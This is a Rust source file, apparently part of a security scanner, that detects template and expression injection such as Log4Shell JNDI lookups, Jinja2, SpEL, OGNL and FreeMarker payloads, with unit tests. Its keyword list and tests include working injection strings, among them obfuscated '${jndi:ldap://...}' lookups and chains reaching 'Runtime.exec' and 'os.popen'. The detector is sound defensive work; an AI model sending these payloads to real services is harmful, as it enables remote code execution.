//! Template and expression injection.
//!
//! A template engine or an expression language evaluates what is inside its
//! delimiters. Injection needs the delimiters and something worth
//! evaluating: a lookup that reaches out (`${jndi:…}`), a way into the
//! runtime (`T(java.lang.Runtime)`, `__class__.__mro__`), or the arithmetic
//! that probes whether evaluation happens at all (`{{7*7}}`).
//!
//! Lookups that rewrite their own text are resolved first, so that
//! `${${lower:j}${::-n}di:…}` reads as `${jndi:…}`.

/// Rounds of resolving nested lookups. Each round removes at least one, so
/// the work is bounded by this times the value's length.
const MAX_ROUNDS: usize = 8;

/// Delimiters that open an evaluated expression, and what closes them.
const DELIMITERS: &[(&str, &str)] = &[
    ("${", "}"),
    ("#{", "}"),
    ("*{", "}"),
    ("@{", "}"),
    ("{{", "}}"),
    ("{%", "%}"),
    ("<%=", "%>"),
    ("<%", "%>"),
    ("<#", ">"),
    ("[[", "]]"),
];

/// The first two bytes of every opening delimiter. A value with none of
/// them holds no lookup to resolve and no expression, so it is passed over
/// without the copy and the scans; most ordinary values are such. This
/// holds only while `resolve_lookups` rewrites nothing but `${…}`: a
/// rewrite that can create a delimiter from other text must be checked
/// for here too.
const OPENINGS: &[&[u8; 2]] = &[
    b"${", b"#{", b"*{", b"@{", b"{{", b"{%", b"<%", b"<#", b"[[",
];

/// What inside an expression reaches the runtime, in lower case.
const RUNTIME: &[&str] = &[
    "jndi:",
    "java.lang",
    "getruntime",
    "processbuilder",
    "getclass",
    "classloader",
    "forname(",
    "t(java",
    "@java",
    "#context",
    "#_memberaccess",
    "#request",
    "#application",
    "__class__",
    "__mro__",
    "__subclasses__",
    "__globals__",
    "__builtins__",
    "__import__",
    "__init__",
    "os.popen",
    "subprocess",
    "lipsum",
    "cycler",
    "joiner",
    "namespace.__",
    "self._templatereference",
    "config.items",
    "request.application",
    "freemarker.template.utility",
    "?new(",
    "exec(",
    "eval(",
    "system(",
    "constructor.constructor",
    "process.mainmodule",
    "require(",
];

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct TemplateFinding {
    /// What was recognised inside the expression.
    pub(crate) what: String,
    /// It reaches the runtime, rather than only probing for evaluation.
    pub(crate) runtime: bool,
}

/// Resolves the lookups Log4j and similar libraries apply to their own
/// text: `${lower:x}`, `${upper:x}`, `${::-x}`, `${env:NAME:-x}` and the
/// like become `x` (or its case-folded form), innermost first.
// Only `${` starts a rewrite; `analyze` skips values without any opening
// on that assumption (see `OPENINGS`).
fn resolve_lookups(value: &[u8]) -> Vec<u8> {
    let mut text = value.to_vec();
    for _ in 0..MAX_ROUNDS {
        // One pass: a `}` closes the most recent `${`, whose body therefore
        // holds no other lookup. Linear in the length of the text.
        let mut out = Vec::with_capacity(text.len());
        let (mut copied, mut open, mut changed) = (0, None, false);
        let mut i = 0;
        while i < text.len() {
            if text[i..].starts_with(b"${") {
                open = Some(i);
                i += 2;
                continue;
            }
            if text[i] == b'}' {
                if let Some(start) = open.take() {
                    if let Some(resolved) = resolve_one(&text[start + 2..i]) {
                        out.extend_from_slice(&text[copied..start]);
                        out.extend_from_slice(&resolved);
                        copied = i + 1;
                        changed = true;
                    }
                }
            }
            i += 1;
        }
        out.extend_from_slice(&text[copied..]);
        text = out;
        if !changed {
            break;
        }
    }
    text
}

/// The text one lookup body stands for, if it is one that only rewrites
/// text. Lookups that do something else (`jndi:`) are left in place.
fn resolve_one(body: &[u8]) -> Option<Vec<u8>> {
    let lower = body.to_ascii_lowercase();
    for (prefix, fold) in [(&b"lower:"[..], Some(false)), (b"upper:", Some(true))] {
        if lower.starts_with(prefix) {
            let rest = &body[prefix.len()..];
            return Some(match fold {
                Some(true) => rest.to_ascii_uppercase(),
                _ => rest.to_ascii_lowercase(),
            });
        }
    }
    // `${anything:-default}` and `${::-x}`: an unset name gives the default.
    if let Some(at) = body.windows(2).position(|w| w == b":-") {
        let name = &lower[..at];
        if !name.starts_with(b"jndi") {
            return Some(body[at + 2..].to_vec());
        }
    }
    None
}

/// The expressions in `value`: the text between each opening delimiter and
/// its close (or the end of the value), lower-cased.
fn expressions(value: &[u8]) -> Vec<Vec<u8>> {
    let mut found = Vec::new();
    for (open, close) in DELIMITERS {
        let mut rest = value;
        while let Some(at) = rest.windows(open.len()).position(|w| w == open.as_bytes()) {
            let inner = &rest[at + open.len()..];
            let end = inner
                .windows(close.len())
                .position(|w| w == close.as_bytes())
                .unwrap_or(inner.len());
            found.push(inner[..end].to_ascii_lowercase());
            rest = &inner[end.min(inner.len())..];
        }
    }
    found
}

/// Arithmetic between two numbers or a quoted string: what an attacker
/// sends to see whether the expression is evaluated (`7*7`, `7*'7'`).
fn probe(expression: &[u8]) -> bool {
    let compact: Vec<u8> = expression
        .iter()
        .copied()
        .filter(|b| !b.is_ascii_whitespace())
        .collect();
    compact.windows(3).any(|w| {
        w[0].is_ascii_digit()
            && matches!(w[1], b'*' | b'+' | b'-' | b'/' | b'%')
            && (w[2].is_ascii_digit() || matches!(w[2], b'\'' | b'"'))
    }) && compact
        .iter()
        .all(|&b| b.is_ascii_digit() || b"*+-/%()'\".".contains(&b))
}

/// What, if anything, `value` asks a template engine to evaluate.
pub(crate) fn analyze(value: &[u8]) -> Option<TemplateFinding> {
    if !value
        .windows(2)
        .any(|w| OPENINGS.iter().any(|open| w == *open))
    {
        return None;
    }
    let resolved = resolve_lookups(value);
    let mut probed = None;
    for expression in expressions(&resolved) {
        // Spaces and line breaks inside an expression do not hide a name.
        let compact: Vec<u8> = expression
            .iter()
            .copied()
            .filter(|b| !b.is_ascii_whitespace())
            .collect();
        if let Some(name) = RUNTIME
            .iter()
            .find(|name| compact.windows(name.len()).any(|w| w == name.as_bytes()))
        {
            return Some(TemplateFinding {
                what: (*name).to_string(),
                runtime: true,
            });
        }
        if probed.is_none() && probe(&expression) {
            probed = Some(TemplateFinding {
                what: String::from_utf8_lossy(&compact).into_owned(),
                runtime: false,
            });
        }
    }
    probed
}

#[cfg(test)]
mod tests {
    use super::*;

    fn what(value: &str) -> Option<(String, bool)> {
        analyze(value.as_bytes()).map(|f| (f.what, f.runtime))
    }

    #[test]
    fn every_delimiter_starts_with_an_opening() {
        // A delimiter the shortcut does not know would never be looked for.
        for (open, _) in DELIMITERS {
            assert!(
                OPENINGS.iter().any(|o| open.as_bytes().starts_with(*o)),
                "{open} is not covered by OPENINGS"
            );
        }
        assert_eq!(what("${7*7"), Some(("7*7".into(), false)));
        assert_eq!(what("$ {7*7}"), None);
    }

    #[test]
    fn lookups_and_ways_into_the_runtime() {
        assert_eq!(
            what("${jndi:ldap://203.0.113.5/a}"),
            Some(("jndi:".into(), true))
        );
        assert_eq!(
            what("${${lower:j}${upper:n}d${::-i}:ldap://x/a}"),
            Some(("jndi:".into(), true))
        );
        assert_eq!(
            what("${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}"),
            Some(("jndi:".into(), true))
        );
        assert_eq!(
            what("{{ ''.__class__.__mro__[1].__subclasses__() }}"),
            Some(("__class__".into(), true))
        );
        assert_eq!(
            what("${T(java.lang.Runtime).getRuntime().exec('id')}"),
            Some(("java.lang".into(), true))
        );
        assert_eq!(
            what("%{(#_memberAccess['allowStaticMethodAccess']=true)}"),
            None,
            "OGNL in %{{}} has no delimiter here"
        );
        assert_eq!(
            what("#{(#_memberAccess['allowStaticMethodAccess']=true)}"),
            Some(("#_memberaccess".into(), true))
        );
        assert_eq!(
            what("<#assign ex=\"freemarker.template.utility.Execute\"?new()>"),
            Some(("freemarker.template.utility".into(), true))
        );
        assert_eq!(
            what("{{ cycler.__init__.__globals__.os.popen('id').read() }}"),
            Some(("__globals__".into(), true))
        );
    }

    #[test]
    fn an_evaluation_probe_is_recognised_as_such() {
        assert_eq!(what("{{7*7}}"), Some(("7*7".into(), false)));
        assert_eq!(what("${7*'7'}"), Some(("7*'7'".into(), false)));
        assert_eq!(what("<%= 7 * 7 %>"), Some(("7*7".into(), false)));
    }

    #[test]
    fn ordinary_text_with_braces_is_not_an_expression() {
        for value in [
            "hello {name}",
            "price: ${price}",
            "{{user.name}}",
            "#{id}",
            "see section [[intro]]",
            "{\"a\": {\"b\": 1}}",
            "2*3 = 6",
            "${HOME}/bin",
            "a {{ b }} c",
            "",
        ] {
            assert_eq!(what(value), None, "{value}");
        }
    }

    #[test]
    fn nested_lookups_cannot_make_it_loop() {
        let deep = "${".repeat(5000) + &"}".repeat(5000);
        assert_eq!(what(&deep), None);
        let many = "${::-a}".repeat(5000);
        let _ = analyze(many.as_bytes());
    }
}
